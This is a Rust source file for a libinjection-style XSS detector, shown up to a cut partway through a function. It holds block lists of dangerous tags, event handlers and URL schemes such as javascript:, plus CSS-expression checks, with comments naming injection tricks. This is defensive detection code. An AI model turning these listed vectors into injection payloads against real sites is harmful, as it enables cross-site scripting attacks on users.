//! CORUS XSS detector (`@detectXSS`).
//!
//! An HTML5-style tag/attribute scanner, run in four starting contexts like
//! libinjection: HTML data, and inside a double-quoted, single-quoted or
//! unquoted attribute value. It reports dangerous tags, event-handler
//! attributes, script-capable URL schemes (after the same entity decoding and
//! tab/newline stripping a browser performs) and CSS expressions.

/// Tags dangerous by their mere presence: script execution, active
/// embedding, legacy vectors, SVG animation elements (SMIL can fire
/// handlers and retarget hrefs) and the MathML text-integration points
/// (`mtext`, `annotation-xml`, `mglyph`, `malignmark`) whose content is
/// re-parsed as HTML -- the classic mXSS seam. The remaining formerly
/// listed tags (svg/math/style/link/meta/base/form/noscript/template/
/// marquee) are ordinary benign markup until their attributes or
/// content say otherwise: they fall through to attribute checks (plus
/// style content) in `scan`, and inner markup keeps being scanned, so
/// a nested script, handler or script-URL inside them is still caught.
// Sorted for binary search (as are URL_ATTRS and HANDLERS below).
const BAD_TAGS: &[&[u8]] = &[
    b"animate",
    b"annotation-xml",
    b"applet",
    b"comment",
    b"embed",
    b"foreignobject",
    b"frame",
    b"frameset",
    b"handler",
    b"iframe",
    b"import",
    b"isindex",
    b"listener",
    b"malignmark",
    b"mglyph",
    b"mtext",
    b"object",
    b"portal",
    b"script",
    b"set",
    b"vmlframe",
    b"xml",
    b"xss",
];

const URL_ATTRS: &[&[u8]] = &[
    b"action",
    b"background",
    b"by",
    b"cite",
    b"classid",
    b"code",
    b"codebase",
    b"data",
    b"dynsrc",
    b"formaction",
    b"from",
    b"href",
    b"lowsrc",
    b"poster",
    b"src",
    b"srcdoc",
    b"to",
    b"values",
    b"xlink:href",
];

/// Event-handler attributes browsers actually fire. An unknown `on*`
/// attribute (`online`, `onion`, `once`, ...) is inert markup, not XSS:
/// whitelisting known handlers keeps those benign names unflagged.
const HANDLERS: &[&[u8]] = &[
    b"onabort",
    b"onactivate",
    b"onafterprint",
    b"onanimationcancel",
    b"onanimationend",
    b"onanimationiteration",
    b"onanimationstart",
    b"onauxclick",
    b"onbeforeactivate",
    b"onbeforecopy",
    b"onbeforecut",
    b"onbeforeeditfocus",
    b"onbeforeinput",
    b"onbeforepaste",
    b"onbeforeprint",
    b"onbeforeunload",
    b"onbegin",
    b"onblur",
    b"oncanplay",
    b"oncanplaythrough",
    b"onchange",
    b"onclick",
    b"onclose",
    b"oncontextmenu",
    b"oncontrolselect",
    b"oncopy",
    b"oncuechange",
    b"oncut",
    b"ondataavailable",
    b"ondatasetchanged",
    b"ondatasetcomplete",
    b"ondblclick",
    b"ondrag",
    b"ondragdrop",
    b"ondragend",
    b"ondragenter",
    b"ondragleave",
    b"ondragover",
    b"ondragstart",
    b"ondrop",
    b"ondurationchange",
    b"onemptied",
    b"onend",
    b"onended",
    b"onerror",
    b"onerrorupdate",
    b"onfilterchange",
    b"onfinish",
    b"onfocus",
    b"onfocusin",
    b"onfocusout",
    b"onformdata",
    b"onfullscreenchange",
    b"ongotpointercapture",
    b"onhashchange",
    b"onhelp",
    b"oninput",
    b"oninvalid",
    b"onkeydown",
    b"onkeypress",
    b"onkeyup",
    b"onlayoutcomplete",
    b"onload",
    b"onloadeddata",
    b"onloadedmetadata",
    b"onloadstart",
    b"onlosecapture",
    b"onlostpointercapture",
    b"onmessage",
    b"onmessageerror",
    b"onmousedown",
    b"onmouseenter",
    b"onmouseleave",
    b"onmousemove",
    b"onmouseout",
    b"onmouseover",
    b"onmouseup",
    b"onmousewheel",
    b"onmove",
    b"onmoveend",
    b"onmovestart",
    b"onoffline",
    b"ononline",
    b"onpagehide",
    b"onpageshow",
    b"onpaste",
    b"onpause",
    b"onplay",
    b"onplaying",
    b"onpointercancel",
    b"onpointerdown",
    b"onpointerenter",
    b"onpointerleave",
    b"onpointermove",
    b"onpointerout",
    b"onpointerover",
    b"onpointerup",
    b"onpopstate",
    b"onprogress",
    b"onpropertychange",
    b"onratechange",
    b"onreadystatechange",
    b"onrepeat",
    b"onreset",
    b"onresize",
    b"onresizeend",
    b"onresizestart",
    b"onrowenter",
    b"onrowexit",
    b"onrowsdelete",
    b"onrowsinserted",
    b"onscroll",
    b"onscrollend",
    b"onsearch",
    b"onsecuritypolicyviolation",
    b"onseeked",
    b"onseeking",
    b"onselect",
    b"onselectionchange",
    b"onselectstart",
    b"onslotchange",
    b"onstalled",
    b"onstart",
    b"onstop",
    b"onstorage",
    b"onsubmit",
    b"onsuspend",
    b"ontimeupdate",
    b"ontoggle",
    b"ontouchcancel",
    b"ontouchend",
    b"ontouchmove",
    b"ontouchstart",
    b"ontransitioncancel",
    b"ontransitionend",
    b"ontransitionrun",
    b"ontransitionstart",
    b"onunload",
    b"onvolumechange",
    b"onwaiting",
    b"onwheel",
    b"onzoom",
];

#[derive(Clone, Copy, PartialEq)]
enum Ctx {
    Data,
    Dq,
    Sq,
    Unquoted,
}

fn is_space(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r' | 0x0c | 0x0b | 0)
}

/// SWAR scan for the four trigger bytes (`<`, `=`, `:`, `&`): the
/// scalar `any()` this replaces cost ~0.6 ns/B on trigger-free
/// input, which is the common benign case at 4 KiB.
fn has_trigger(input: &[u8]) -> bool {
    const ONES: u64 = 0x0101_0101_0101_0101;
    let has_zero = |x: u64| x.wrapping_sub(ONES) & !x & 0x8080_8080_8080_8080 != 0;
    let mut chunks = input.chunks_exact(8);
    for ch in &mut chunks {
        let Ok(arr) = <[u8; 8]>::try_from(ch) else {
            continue;
        };
        let x = u64::from_le_bytes(arr);
        if has_zero(x ^ ONES.wrapping_mul(b'<' as u64))
            || has_zero(x ^ ONES.wrapping_mul(b'=' as u64))
            || has_zero(x ^ ONES.wrapping_mul(b':' as u64))
            || has_zero(x ^ ONES.wrapping_mul(b'&' as u64))
        {
            return true;
        }
    }
    chunks
        .remainder()
        .iter()
        .any(|&b| matches!(b, b'<' | b'=' | b':' | b'&'))
}

/// Exact SWAR zero-byte mask: high bit set in each byte lane of `x`
/// that is zero (no false positives, unlike the subtract-ones form).
#[inline]
fn zero_mask(x: u64) -> u64 {
    const LOW7: u64 = 0x7f7f_7f7f_7f7f_7f7f;
    !((x & LOW7).wrapping_add(LOW7) | x) & 0x8080_8080_8080_8080
}

/// First index of byte `b` in `s`, SWAR-scanned. The scalar
/// `iter().position(..)` loops this replaces ran at multiple ns/byte
/// over long attribute values, comments and style bodies.
fn find_byte(s: &[u8], b: u8) -> Option<usize> {
    const ONES: u64 = 0x0101_0101_0101_0101;
    let pat = ONES.wrapping_mul(b as u64);
    let mut i = 0usize;
    while i + 8 <= s.len() {
        let Ok(arr) = <[u8; 8]>::try_from(&s[i..i + 8]) else {
            break;
        };
        let mask = zero_mask(u64::from_le_bytes(arr) ^ pat);
        if mask != 0 {
            return Some(i + (mask.trailing_zeros() / 8) as usize);
        }
        i += 8;
    }
    s[i..].iter().position(|&c| c == b).map(|p| i + p)
}

/// First occurrence of the two-byte pair `a, b` in `s`.
fn find_pair(s: &[u8], a: u8, b: u8) -> Option<usize> {
    let mut from = 0usize;
    while let Some(p) = find_byte(&s[from..], a) {
        let p = from + p;
        if s.get(p + 1) == Some(&b) {
            return Some(p);
        }
        from = p + 1;
    }
    None
}

/// Whether `s` contains a space-class byte (`is_space`), SWAR-scanned:
/// the scalar `any(is_space)` in `try_detect` scanned the whole input
/// at scalar speed on every call that reached it.
fn has_space(s: &[u8]) -> bool {
    const ONES: u64 = 0x0101_0101_0101_0101;
    let mut i = 0usize;
    while i + 8 <= s.len() {
        let Ok(arr) = <[u8; 8]>::try_from(&s[i..i + 8]) else {
            break;
        };
        let x = u64::from_le_bytes(arr);
        let mut mask = 0u64;
        for b in [b' ', b'\t', b'\n', b'\r', 0x0c, 0x0b, 0] {
            mask |= zero_mask(x ^ ONES.wrapping_mul(b as u64));
        }
        if mask != 0 {
            return true;
        }
        i += 8;
    }
    s[i..].iter().any(|&b| is_space(b))
}

/// First index of a space-class byte or `>` (unquoted attribute
/// value terminators), SWAR-scanned.
fn find_space_or_gt(s: &[u8]) -> Option<usize> {
    const ONES: u64 = 0x0101_0101_0101_0101;
    let mut i = 0usize;
    while i + 8 <= s.len() {
        let Ok(arr) = <[u8; 8]>::try_from(&s[i..i + 8]) else {
            break;
        };
        let x = u64::from_le_bytes(arr);
        let mut mask = 0u64;
        for b in [b' ', b'\t', b'\n', b'\r', 0x0c, 0x0b, 0, b'>'] {
            mask |= zero_mask(x ^ ONES.wrapping_mul(b as u64));
        }
        if mask != 0 {
            return Some(i + (mask.trailing_zeros() / 8) as usize);
        }
        i += 8;
    }
    s[i..].iter().position(|&b| is_space(b) || b == b'>').map(|p| i + p)
}

/// First case-insensitive occurrence of `p` in `s`, where `p` starts
/// with a non-alphabetic byte (`<script`, `</style`): jump between
/// occurrences of that byte instead of comparing a window at every
/// offset, which was the scalar hot spot on comment/style bodies.
fn find_ci(s: &[u8], p: &[u8]) -> Option<usize> {
    debug_assert!(!p.is_empty() && !p[0].is_ascii_alphabetic());
    let mut from = 0usize;
    while from + p.len() <= s.len() {
        let i = from + find_byte(&s[from..], p[0])?;
        if s[i..].len() >= p.len() && s[i..i + p.len()].eq_ignore_ascii_case(p) {
            return Some(i);
        }
        from = i + 1;
    }
    None
}

fn contains_ci(s: &[u8], p: &[u8]) -> bool {
    find_ci(s, p).is_some()
}

/// Membership in a sorted byte-string table, with an inline
/// lexicographic compare. `slice::binary_search` on `&[u8]` lowers
/// each comparison to a `memcmp` call, which measured several times
/// slower than the linear scans it replaced on tag/attribute names;
/// names here are a few bytes, so an inlined loop wins.
#[inline]
fn table_contains(table: &[&[u8]], name: &[u8]) -> bool {
    // Small tables: linear scan with inline equality (length check
    // rejects most entries) beats binary search overhead; the large
    // handler table keeps the binary search.
    if table.len() <= 32 {
        return table.iter().any(|probe| {
            probe.len() == name.len() && {
                let mut i = 0;
                while i < name.len() && probe[i] == name[i] {
                    i += 1;
                }
                i == name.len()
            }
        });
    }
    table
        .binary_search_by(|probe| {
            let n = probe.len().min(name.len());
            let mut i = 0;
            while i < n {
                match probe[i].cmp(&name[i]) {
                    std::cmp::Ordering::Equal => i += 1,
                    other => return other,
                }
            }
            probe.len().cmp(&name.len())
        })
        .is_ok()
}

/// Lowercased copy only when an uppercase byte is actually present
/// (the common case in attribute/tag names is already lowercase, and
/// `to_ascii_lowercase` on a slice always allocates).
fn lower_cow(s: &[u8]) -> std::borrow::Cow<'_, [u8]> {
    if s.iter().any(|b| b.is_ascii_uppercase()) {
        std::borrow::Cow::Owned(s.to_ascii_lowercase())
    } else {
        std::borrow::Cow::Borrowed(s)
    }
}

/// Script-capable URL scheme check. Entities are decoded and what browsers
/// ignore inside URLs (tab, CR, LF, other C0 controls, leading spaces) is
/// skipped by index -- no copy of the rest, no `remove(0)` loop -- and only
/// the scheme prefix is ever compared, so a huge value costs one decode.
/// First bytes of a URL value as a browser reads its scheme: entities
/// decoded, C0 controls dropped, leading spaces skipped, lowercased.
/// With `slashify`, backslashes read as slashes (browsers treat `\` as
/// `/` in special-scheme URLs, so `\\evil.example` is protocol-relative).
fn url_prefix(v: &[u8], slashify: bool) -> ([u8; 32], usize) {
    fn collect(bytes: &[u8], slashify: bool, prefix: &mut [u8; 32], n: &mut usize) {
        for &b in bytes {
            if b < 0x20 {
                continue;
            }
            if *n == 0 && b == b' ' {
                continue; // leading spaces, skipped by position not by shifting
            }
            if *n == prefix.len() {
                break;
            }
            prefix[*n] = if slashify && b == b'\\' {
                b'/'
            } else {
                b.to_ascii_lowercase()
            };
            *n += 1;
        }
    }
    // Entity decoding is the identity up to the first `&`, so when the
    // 32 prefix bytes are already collected before it (the usual long
    // URL), decoding -- and allocating a copy of -- the whole value
    // cannot change the prefix and is skipped. Only a value whose
    // scheme region actually contains an entity pays for the decode.
    // The scan stops at 32 collected bytes, so a long value costs
    // only its scheme region, not its length.
    let mut prefix = [0u8; 32];
    let mut n = 0;
    let mut amp = false;
    for &b in v {
        if b == b'&' {
            amp = true;
            break;
        }
        collect(&[b], slashify, &mut prefix, &mut n);
        if n == prefix.len() {
            return (prefix, n);
        }
    }
    if !amp {
        return (prefix, n);
    }
    let dec = crate::transforms::Transform::HtmlEntityDecode.apply(v);
    let mut prefix = [0u8; 32];
    let mut n = 0;
    collect(&dec, slashify, &mut prefix, &mut n);
    (prefix, n)
}

fn dangerous_url(v: &[u8]) -> bool {
    const SCHEMES: &[&[u8]] = &[
        b"javascript:",
        b"vbscript:",
        b"livescript:",
        b"data:text/html",
        b"data:image/svg",
        // Only the scriptable application type; data:application/pdf and
        // friends are ordinary downloads, not XSS.
        b"data:application/xhtml+xml",
    ];
    let (prefix, n) = url_prefix(v, false);
    SCHEMES.iter().any(|sc| prefix[..n].starts_with(sc))
}

/// Absolute or protocol-relative http(s) target. Relative paths, fragments
/// and empty values stay benign; an injected form/base/stylesheet pointing
/// off-origin is the dangerous shape. The detector cannot know the site's
/// own origin, so even a same-site absolute URL is reported here.
fn external_url(v: &[u8]) -> bool {
    let (prefix, n) = url_prefix(v, true);
    let p = &prefix[..n];
    p.starts_with(b"//") || p.starts_with(b"http:") || p.starts_with(b"https:")
}

fn data_css_url(v: &[u8]) -> bool {
    let (prefix, n) = url_prefix(v, false);
    prefix[..n].starts_with(b"data:text/css")
}

/// CSS as the old parsers read it: escapes and entities decoded,
/// lowercased, comments removed (`expr/*XSS*/ession(...)` reads as
/// `expression(...)`) and whitespace squeezed out.
fn squeezed_css(v: &[u8]) -> Vec<u8> {
    // Fast path: with no CSS escape and no entity, both decodes are
    // the identity, so lowercasing, comment stripping and whitespace
    // squeezing fuse into one pass with one allocation (the general
    // path below allocated three times and scanned four).
    if !v.contains(&b'\\') && !v.contains(&b'&') {
        let mut out = Vec::with_capacity(v.len());
        let mut i = 0;
        while i < v.len() {
            if v[i..].starts_with(b"/*") {
                match find_pair(&v[i + 2..], b'*', b'/') {
                    Some(p) => i += 2 + p + 2,
                    None => break,
                }
            } else {
                if !is_space(v[i]) {
                    out.push(v[i].to_ascii_lowercase());
                }
                i += 1;
            }
        }
        return out;
    }
    let d = crate::transforms::Transform::CssDecode.apply(v);
    let d = crate::transforms::Transform::HtmlEntityDecode
        .apply(&d)
        .to_ascii_lowercase();
    let mut stripped = Vec::with_capacity(d.len());
    let mut i = 0;
    while i < d.len() {
        if d[i..].starts_with(b"/*") {
            match find_pair(&d[i + 2..], b'*', b'/') {
                Some(p) => i += 2 + p + 2,
                None => break,
            }
        } else {
            stripped.push(d[i]);
            i += 1;
        }
    }
    stripped.into_iter().filter(|b| !is_space(*b)).collect()
}

fn css_has(squeezed: &[u8], p: &[u8]) -> bool {
    // Search by first byte (SWAR) instead of comparing a window at
    // every offset; the patterns searched for are 9+ bytes, so most
    // offsets are rejected by the first byte alone.
    if p.is_empty() || p.len() > squeezed.len() {
        return p.is_empty();
    }
    let mut from = 0usize;
    while from + p.len() <= squeezed.len() {
        let Some(i) = find_byte(&squeezed[from..], p[0]) else {
            return false;
        };
        let i = from + i;
        if squeezed[i..].starts_with(p) {
            return true;
        }
        from = i + 1;
    }
    false
}

fn dangerous_style(v: &[u8]) -> bool {
    let squeezed = squeezed_css(v);
    css_has(&squeezed, b"expression(")
        || css_has(&squeezed, b"javascript:")
        || css_has(&squeezed, b"-moz-binding")
        || css_has(&squeezed, b"behavior:")
        || css_has(&squeezed, b"vbscript:")
}

/// Content of a `<style>` element. Beyond the attribute checks, an
/// injected sheet that imports another sheet or pulls an external or
/// scriptable `url(...)` is CSS injection (defacement, exfiltration via
/// attribute selectors); plain declarations and relative/data-image
/// URLs stay benign.
fn dangerous_style_content(v: &[u8]) -> bool {
    let squeezed = squeezed_css(v);
    if css_has(&squeezed, b"expression(")
        || css_has(&squeezed, b"javascript:")
        || css_has(&squeezed, b"-moz-binding")
        || css_has(&squeezed, b"behavior:")
        || css_has(&squeezed, b"vbscript:")
        || css_has(&squeezed, b"@import")
    {
        return true;
    }
    // Jump between `url(` occurrences by first byte instead of
    // stepping one byte at a time; a non-dangerous `url(` resumes
    // the search after it, exactly as the stepping loop did.
    let mut i = 0;
    while i + 4 <= squeezed.len() {
        let Some(p) = find_byte(&squeezed[i..], b'u') else {
            break;
        };
        i += p;
        if i + 4 > squeezed.len() {
            break;
        }
        if &squeezed[i..i + 4] == b"url(" {
            let rest = &squeezed[i + 4..];
            let rest = rest
                .strip_prefix(b"\"")
                .or_else(|| rest.strip_prefix(b"'"))
                .unwrap_or(rest);
            if rest.starts_with(b"//")
                || rest.starts_with(b"\\\\")
                || rest.starts_with(b"http:")
                || rest.starts_with(b"https:")
                || rest.starts_with(b"data:text")
            {
                return true;
            }
            i += 4;
        } else {
            i += 1;
        }
    }
    false
}

/// Tag-specific attribute verdicts for the conditional tags, evaluated
/// per attribute occurrence (duplicate attributes: browsers take the
/// first, a WAF reports any dangerous one). `rel_load`/`href_risky`
/// carry the link pair across attribute order.
fn check_tag_attr(
    tag: &[u8],
    name: &[u8],
    value: &[u8],
    rel_load: &mut bool,
    href_risky: &mut bool,
) -> Option<&'static str> {
    if name == b"formaction" && external_url(value) {
        return Some("external-form-action");
    }
    match tag {
        b"form" if name == b"action" && external_url(value) => Some("external-form-action"),
        b"base" if name == b"href" && external_url(value) => Some("external-base"),
        b"meta" if name == b"http-equiv" => {
            let dec = crate::transforms::Transform::HtmlEntityDecode.apply(value);
            let norm: Vec<u8> = dec
                .iter()
                .filter(|b| **b > 0x20)
                .map(|b| b.to_ascii_lowercase())
                .collect();
            if norm == b"refresh" {
                Some("meta-refresh")
            } else if norm == b"set-cookie" {
                Some("meta-set-cookie")
            } else {
                None
            }
        }
        b"link" if name == b"rel" => {
            let dec = crate::transforms::Transform::HtmlEntityDecode.apply(value);
            let lower = lower_cow(&dec);
            for tok in lower.split(|b| is_space(*b)) {
                if tok == b"import" {
                    return Some("link-import");
                }
                if tok == b"stylesheet" {
                    *rel_load = true;
                }
            }
            None
        }
        b"link" if name == b"href" => {
            if external_url(value) || data_css_url(value) {
                *href_risky = true;
            }
            None
        }
        _ => None,
    }
}

/// Shared state of the attribute scans of one [`scan`] call.
///
/// Every `<tag` starts an attribute scan, also inside an earlier tag that
/// never closed (`<a <a <a ...`), and each such scan ran to the end of
/// the input: O(n^2) -- 64 KiB of `<a ` took ~3.6 s, 256 KiB about a
/// minute (with the default 1 s budget, each such request burned 1 s of
/// CPU and ended in 503). The state of a scan at the top of its loop is
/// its position plus what [`check_tag_attr`] can still use: the tag
/// class and, for `<link>`, the two flags it accumulates. A scan that
/// finds something ends the whole detection, so a (state, position)
/// already explored is known to lead to nothing: later scans stop there
/// (exact). A linear work ceiling covers scans that never resynchronize
/// (one long name run entered at every offset): past it, a tag starting
/// inside a region an earlier scan already parsed gets no attribute scan
/// of its own. Tag names, comments, declarations and `<style>` content
/// are still checked at every `<`.
///
/// Ordinary markup never re-reads much, so the memo stays inactive (no
/// allocation, one branch per attribute) until the scans have re-read
/// the input once; small hostile payloads pay nothing for it.
struct AttrMemo {
    /// One bit plane per scan state, allocated on first use once active.
    seen: Vec<u64>,
    /// 1 + word offset of each state's plane in `seen`; 0 = none yet.
    plane: [usize; 8],
    words: usize,
    active: bool,
    work: usize,
    reach: usize,
}

impl AttrMemo {
    fn new(n: usize) -> AttrMemo {
        AttrMemo {
            seen: Vec::new(),
            plane: [0; 8],
            words: (n + 1).div_ceil(64),
            active: false,
            work: 0,
            reach: 0,
        }
    }

    /// True if `i` was already a loop top of an attribute scan in state
    /// `key` (see [`attr_state`]) since the memo became active.
    #[inline]
    fn visit(&mut self, key: usize, i: usize) -> bool {
        self.active && self.visit_active(key, i)
    }

    fn visit_active(&mut self, key: usize, i: usize) -> bool {
        let base = match self.plane[key] {
            0 => {
                let b = self.seen.len();
                self.seen.resize(b + self.words, 0);
                self.plane[key] = b + 1;
                b
            }
            p => p - 1,
        };
        let (w, b) = (base + i / 64, 1u64 << (i % 64));
        let was = self.seen[w] & b != 0;
        self.seen[w] |= b;
        was
    }

    fn done(&mut self, start: usize, end: usize, n: usize) {
        self.work += end.saturating_sub(start);
        self.reach = self.reach.max(end);
        if self.work > n + 1024 {
            self.active = true;
        }
    }

    /// Past the ceiling, a tag inside an already parsed region is skipped.
    fn exhausted(&self, tag_start: usize, n: usize) -> bool {
        tag_start < self.reach && self.work > 4 * n + 65_536
    }
}

/// Memo key of an attribute scan: the tags [`check_tag_attr`] treats
/// apart, and for `<link>` its two flags; every other tag behaves alike.
#[inline]
fn attr_state(tag: &[u8], rel_load: bool, href_risky: bool) -> usize {
    match tag {
        b"form" => 1,
        b"base" => 2,
        b"meta" => 3,
        b"link" => 4 + usize::from(rel_load) + 2 * usize::from(href_risky),
        _ => 0,
    }
}

/// Checks attributes starting at s[i] (inside a tag named `tag`, empty
/// when the input starts inside an attribute value). Returns a reason
/// on detection.
fn scan_attrs(
    s: &[u8],
    i: usize,
    tag: &[u8],
    memo: &mut AttrMemo,
) -> Result<Option<&'static str>, crate::budget::Timeout> {
    let mut end = i;
    let r = scan_attrs_from(s, i, tag, memo, &mut end);
    memo.done(i, end, s.len());
    r
}

fn scan_attrs_from(
    s: &[u8],
    mut i: usize,
    tag: &[u8],
    memo: &mut AttrMemo,
    end: &mut usize,
) -> Result<Option<&'static str>, crate::budget::Timeout> {
    let mut ticker = crate::budget::Ticker::new(1024);
    let n = s.len();
    let mut rel_load = false;
    let mut href_risky = false;
    loop {
        ticker.tick()?;
        *end = i;
        if memo.visit(attr_state(tag, rel_load, href_risky), i) {
            return Ok(None);
        }
        while i < n && (is_space(s[i]) || s[i] == b'/' || s[i] == b'"' || s[i] == b'\'') {
            i += 1;
        }
        if i >= n || s[i] == b'>' {
            if tag == b"link" && rel_load && href_risky {
                return Ok(Some("external-stylesheet"));
            }
            return Ok(None);
        }
        let st = i;
        while i < n && !is_space(s[i]) && !matches!(s[i], b'=' | b'>' | b'/') {
            i += 1;
        }
        let name = lower_cow(&s[st..i]);
        while i < n && is_space(s[i]) {
            i += 1;
        }
        if i < n && s[i] == b'=' {
            let value: &[u8];
            i += 1;
            while i < n && is_space(s[i]) {
                i += 1;
            }
            if i < n && (s[i] == b'"' || s[i] == b'\'' || s[i] == b'`') {
                let q = s[i];
                let vs = i + 1;
                let ve = find_byte(&s[vs..], q).map_or(n, |p| vs + p);
                value = &s[vs..ve];
                i = (ve + 1).min(n);
            } else {
                let vs = i;
                while i < n && !is_space(s[i]) && s[i] != b'>' {
                    i += 1;
                }
                value = &s[vs..i];
            }
            if value.len() > 8192 {
                crate::budget::check()?;
            }
            if let Some(r) = check_attr(&name, value) {
                return Ok(Some(r));
            }
            if let Some(r) = check_tag_attr(tag, &name, value, &mut rel_load, &mut href_risky) {
                return Ok(Some(r));
            }
            if value.len() > 8192 {
                // a large style/URL value is one linear pass; expiry
                // during it is inconclusive, not a pass
                crate::budget::check()?;
            }
        } else if name.len() > 2 && name.starts_with(b"on") && i < n {
            // event handler without '=' immediately (e.g. "onload =")
            continue;
        }
        if st == i {
            i += 1;
        }
    }
}

fn check_attr(name: &[u8], value: &[u8]) -> Option<&'static str> {
    // Every handler name starts with "on" and every URL attribute is
    // at most 10 bytes: gating the (sorted-table) binary searches on
    // those facts keeps ordinary attributes (`class`, `id`, prose
    // words reached through the quoted/unquoted contexts) out of them
    // entirely. The gates are exact: no table entry is excluded.
    if name.len() >= 2 && name[0] == b'o' && name[1] == b'n' && table_contains(HANDLERS, name) {
        return Some("event-handler");
    }
    if name == b"style" && dangerous_style(value) {
        return Some("css-expression");
    }
    if ((name.len() <= 10 && table_contains(URL_ATTRS, name)) || name.ends_with(b":href")) && dangerous_url(value) {
        return Some("script-url");
    }
    None
}

fn scan(s: &[u8], ctx: Ctx) -> Result<Option<&'static str>, crate::budget::Timeout> {
    let mut ticker = crate::budget::Ticker::new(1024);
    let n = s.len();
    let mut i = 0;
    let mut memo = AttrMemo::new(n);
    match ctx {
        Ctx::Data => {}
        Ctx::Dq | Ctx::Sq | Ctx::Unquoted => {
            // The input starts inside an attribute value: find where it ends,
            // first check the value itself (e.g. href="<input>"), then the rest
            // is parsed as more attributes of the same tag.
            let end = match ctx {
                Ctx::Dq => find_byte(s, b'"'),
                Ctx::Sq => find_byte(s, b'\''),
                _ => find_space_or_gt(s),
            };
            let Some(end) = end else { return Ok(None) };
            if let Some(r) = scan_attrs(s, end + 1, b"", &mut memo)? {
                return Ok(Some(r));
            }
            i = end + 1;
        }
    }
    // The first `<!--` decides the `<script` trick for every later one
    // (its rest is a superset), so that search runs at most once per scan
    // instead of copying/lowercasing the rest per comment. The other
    // comment checks (backtick, declarations) are bounded by the comment
    // end; the caches below keep them linear even for nested unterminated
    // comments (`<!--<!--<!--...`): a `-->`/`>` search that found its end
    // at `e` (or none) answers every later comment starting before `e`,
    // and a backtick-free interval stays backtick-free for its subsets
    // (comment starts only move forward).
    let mut comment_checked = false;
    let mut close_cache: Option<(usize, usize)> = None; // (search_from, end_of_body)
    let mut gt_cache: Option<(usize, usize)> = None;
    let mut backtick_free_until = 0usize;
    // Same linear-time discipline for `<style>` content: the first
    // `</style` at or after a cached search start answers later starts
    // before it, and a content range already proven clean covers its
    // subsets (nested or unclosed style elements).
    let mut style_close_cache: Option<(usize, usize)> = None;
    let mut style_clean: Option<(usize, usize)> = None;
    while i < n {
        ticker.tick()?;
        let lt = match find_byte(&s[i..], b'<') {
            Some(p) => i + p,
            None => break,
        };
        i = lt + 1;
        if i >= n {
            break;
        }
        if s[i..].starts_with(b"!--") {
            // conditional comments and comment-based tricks, compared in
            // place (case-insensitive) without copying the rest
            let body_start = i + 3;
            let rest = &s[body_start..];
            let cond = rest.len() >= 3 && rest[..3].eq_ignore_ascii_case(b"[if");
            let script = !comment_checked && contains_ci(rest, b"<script");
            comment_checked = true;
            if cond || script {
                return Ok(Some("html-comment-trick"));
            }
            let end = body_end(s, body_start, b"-->", &mut close_cache)?;
            if comment_trick(s, body_start, end, &mut backtick_free_until)? {
                return Ok(Some("html-comment-trick"));
            }
            continue;
        }
        // Markup declarations and processing instructions, as libinjection's
        // HTML5 tokenizer sees them: <!DOCTYPE is reported; <!x, <?x and
        // </<non-letter> are bogus comments checked like comments.
        if s[i] == b'!' || s[i] == b'?' || (s[i] == b'/' && s.get(i + 1).is_some_and(|b| !b.is_ascii_alphabetic())) {
            let body_start = i + 1;
            let body = &s[body_start..];
            if s[i] == b'!' && starts_with_ci(body, b"doctype") {
                return Ok(Some("doctype"));
            }
            if s[i] == b'!' && starts_with_ci(body, b"[cdata[") {
                continue;
            }
            let end = body_end(s, body_start, b">", &mut gt_cache)?;
            if comment_trick(s, body_start, end, &mut backtick_free_until)? {
                return Ok(Some("html-comment-trick"));
            }
            continue;
        }
        if s[i] == b'/' {
            continue;
        }
        if !s[i].is_ascii_alphabetic() {
            continue;
        }
        let st = i;
        while i < n && (s[i].is_ascii_alphanumeric() || s[i] == b':' || s[i] == b'-' || s[i] == b'_') {
            i += 1;
        }
        let tag = lower_cow(&s[st..i]);
        let base = tag.rsplit(|&b| b == b':').next().unwrap_or(&tag);
        // Length gate is exact for the current table: the longest
        // entry is "annotation-xml" (14 bytes).
        if base.len() <= 14 && table_contains(BAD_TAGS, base) {
            return Ok(Some("dangerous-tag"));
        }
        if !memo.exhausted(lt, n) {
            if let Some(r) = scan_attrs(s, i, base, &mut memo)? {
                return Ok(Some(r));
            }
        }
        if base == b"style" {
            let end = match style_close_cache {
                Some((searched_from, end)) if searched_from <= i && i <= end => end,
                _ => {
                    if n - i > 8192 {
                        crate::budget::check()?;
                    }
                    let end = find_ci(&s[i..], b"</style").map_or(n, |p| i + p);
                    if end - i > 8192 {
                        crate::budget::check()?;
                    }
                    style_close_cache = Some((i, end));
                    end
                }
            };
            let covered = matches!(style_clean, Some((a, b)) if a <= i && end <= b);
            if !covered {
                if end - i > 8192 {
                    crate::budget::check()?;
                }
                if dangerous_style_content(&s[i..end]) {
                    return Ok(Some("css-expression"));
                }
                if end - i > 8192 {
                    crate::budget::check()?;
                }
                style_clean = Some((i, end));
            }
        }
    }
    Ok(None)
}

fn starts_with_ci(s: &[u8], p: &[u8]) -> bool {
    s.len() >= p.len() && s[..p.len()].eq_ignore_ascii_case(p)
}

/// End of the body starting at `from`: first occurrence of `close` at or
/// after `from`, or the input end. `cache` memoizes the last search:
/// starts move only forward, so a cached end at or after `from` is also
/// the first close for `from` (none exists between the cached start and
/// that end), which keeps nested unterminated comments linear.
fn body_end(
    s: &[u8],
    from: usize,
    close: &[u8],
    cache: &mut Option<(usize, usize)>,
) -> Result<usize, crate::budget::Timeout> {
    if let Some((searched_from, end)) = *cache {
        if searched_from <= from && from <= end {
            return Ok(end);
        }
    }
    if s.len() - from > 8192 {
        crate::budget::check()?;
    }
    // `close` is ">" or "-->": jump by first byte, verify the rest.
    let mut search = from;
    let end = loop {
        match find_byte(&s[search..], close[0]) {
            Some(p) if s[search + p..].starts_with(close) => break search + p,
            Some(p) => search += p + 1,
            None => break s.len(),
        }
    };
    if end - from > 8192 {
        crate::budget::check()?;
    }
    *cache = Some((from, end));
    Ok(end)
}

/// libinjection's checks on a comment token (`<!--x-->` or a bogus
/// comment such as `<!x>` / `<?x>`), over the body `s[start..end]`: a
/// backtick (old IE ends tags on it), IE conditional comments, `xml`,
/// `import` and `entity` declarations. The backtick scan only covers
/// bytes not already proven backtick-free (`free_until`), so the total
/// work over one scan stays linear.
fn comment_trick(s: &[u8], start: usize, end: usize, free_until: &mut usize) -> Result<bool, crate::budget::Timeout> {
    let c = &s[start..end];
    if (c.len() > 3 && (starts_with_ci(c, b"[if") || starts_with_ci(c, b"xml")))
        || (c.len() > 5 && (starts_with_ci(c, b"import") || starts_with_ci(c, b"entity")))
    {
        return Ok(true);
    }
    let scan_from = start.max(*free_until);
